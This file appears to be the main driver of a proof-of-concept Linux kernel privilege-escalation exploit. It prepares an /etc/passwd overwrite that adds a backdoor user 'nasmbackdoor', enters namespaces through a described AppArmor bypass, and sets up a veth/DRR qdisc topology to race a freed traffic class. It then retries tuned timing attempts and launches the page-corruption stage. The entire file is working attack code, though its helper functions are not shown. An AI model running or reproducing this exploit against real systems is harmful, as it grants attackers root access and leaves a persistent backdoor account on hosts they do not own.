#include "poc.h"

/*
 * Entry point:
 *   1. prepare the /etc/passwd Dirty Pageflags target and pre-userns helper
 *   2. enter user+net namespaces through the AppArmor bypass
 *   3. create the two-TXQ veth / DRR topology for the cross-TXQ race
 *   4. retain the stale class, then run the race and reclaim pipeline
 */

int g_chk_fd[2] = {-1, -1};
/* Fixed defaults; command-line option parsing was intentionally removed. */
const struct opts opt = {
	.workers = 16,
	.max_attempts = 40,
	.lead_ms = 0,
	.x_delay1_us = 100,
	.x_target_count = 40000,
	.x_gso_payload = 65000,
	.x_gso_size = 4,
	.x_chain_count = 8,
	.x_chain_payload = 65000,
	.x_target_start_us = 6300,
	.x_delete_start_us = 6200,
	.x_gso_prio = X_GUARD_CLASS,
};

int main(void)
{
	/* Raise fd limits for target pipes, PTE maps, and the PTY helper. */
	{
		struct rlimit rl;
		if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur < 65536) {
			rl.rlim_cur = rl.rlim_max < 65536 ? rl.rlim_max : 65536;
			setrlimit(RLIMIT_NOFILE, &rl);
		}
	}
	struct route nl;
	unsigned char tx_mac[ETH_ALEN], rx_mac[ETH_ALEN];
	int index, peer_index;
	int retained = 0;
	unsigned int attempt;

	/* Unbuffered logs, CPU map and TSC calibration. */
	setvbuf(stdout, NULL, _IONBF, 0);
	setvbuf(stderr, NULL, _IONBF, 0);
	init_cpu_map();
	calibrate_tsc();
	log_ok("runtime initialized: pid=%d uid=%d cpus=%d tsc=%.0fMHz mem=%lluMB",
	       getpid(), getuid(), g_ncpu, g_tsc_hz / 1000000.0,
	       (unsigned long long)get_available_mem_mb());
	/* Prepare the target file and helper before entering a user namespace. */
	if (prepare_dirty_pageflags_target())
		fatal("dirty pageflags preparation failed");
	log_ok("target ready: %s passwd_user=nasmbackdoor su=%s shell=%s",
	       g_dirty_target_path, g_dirty_exec_path, g_dirty_shell_path);
	log_ok("target spray: base=%p pages/wave=%d waves=%d",
	       (void *)((uintptr_t)DIRTY_SPRAY_SLOT << 39),
	       g_dirty_wave_bases, DIRTY_SPRAY_WAVES);
	log_step("setting up namespaces and network");
	/* AppArmor-safe transition into a private userns + netns. */
	private_namespaces();
	/* Disable IPv6 router advertisements in the private netns. */
	(void)write_text_file("/proc/sys/net/ipv6/conf/all/accept_ra", "0\n");
	(void)write_text_file("/proc/sys/net/ipv6/conf/default/accept_ra", "0\n");
	(void)write_text_file("/proc/sys/net/ipv6/conf/lo/accept_ra", "0\n");
	/* Private veth pair with two TX queues and an mq root qdisc. */
	if (route_open(&nl) || create_veth(&nl, 2))
		fatal("network setup failed");
	/* Resolve the veth ends and bring both up. */
	index = (int)if_nametoindex(TX);
	peer_index = (int)if_nametoindex(RX);
	if (!index || !peer_index)
		fatal("network setup failed");
	if (link_up(&nl, index, "bring dnrtx up") ||
	    link_up(&nl, peer_index, "bring dnrrx up") ||
	    set_link_txqlen(&nl, index, 16384, "set dnrtx txqlen 16384") ||
	    get_mac(RX, rx_mac) || get_mac(TX, tx_mac))
		fatal("network setup failed");
	/* Let the veth links settle before replacing their root qdisc. */
	msleep(2000);
	if (del_root_quiet(&nl, index) || create_mq_root(&nl, index) ||
	    setup_egress_qm(&nl, index, 0))
		fatal("network setup failed");
	log_ok("network ready: %s/if%d %s/if%d tx_mac=%02x:%02x:%02x:%02x:%02x:%02x",
	       TX, index, RX, peer_index,
	       tx_mac[0], tx_mac[1], tx_mac[2], tx_mac[3], tx_mac[4], tx_mac[5]);

	/* Phase 1: pin Z in the module-load window, free X, then rebind Z. */
	for (attempt = 1; attempt <= opt.max_attempts; ++attempt) {
		unsigned int lead_us = opt.lead_ms * 1000U;

		/* Sweep the release lead time on retries. */
		if (attempt > 1)
			lead_us += ((attempt - 1) % 24) * 200U;
		log_step("trigger setup: attempt %u/%u lead=%uus workers=%u",
			 attempt, opt.max_attempts, lead_us, opt.workers);
		if (retention_attempt(&nl, index, attempt, lead_us) == 1) {
			retained = 1;
			break;
		}
		msleep(50);
	}
	if (!retained) {
		log_fail("trigger setup failed");
		return 2;
	}
	log_ok("trigger state ready (attempts used=%u)", attempt);
	/* Phase 2: cross-TXQ trigger, page reclaim and Dirty Pageflags. */
	log_step("running exploitation");
	cc_to_dirty(&nl, index, peer_index, tx_mac, rx_mac);
	close(nl.fd);
	return 0;
}
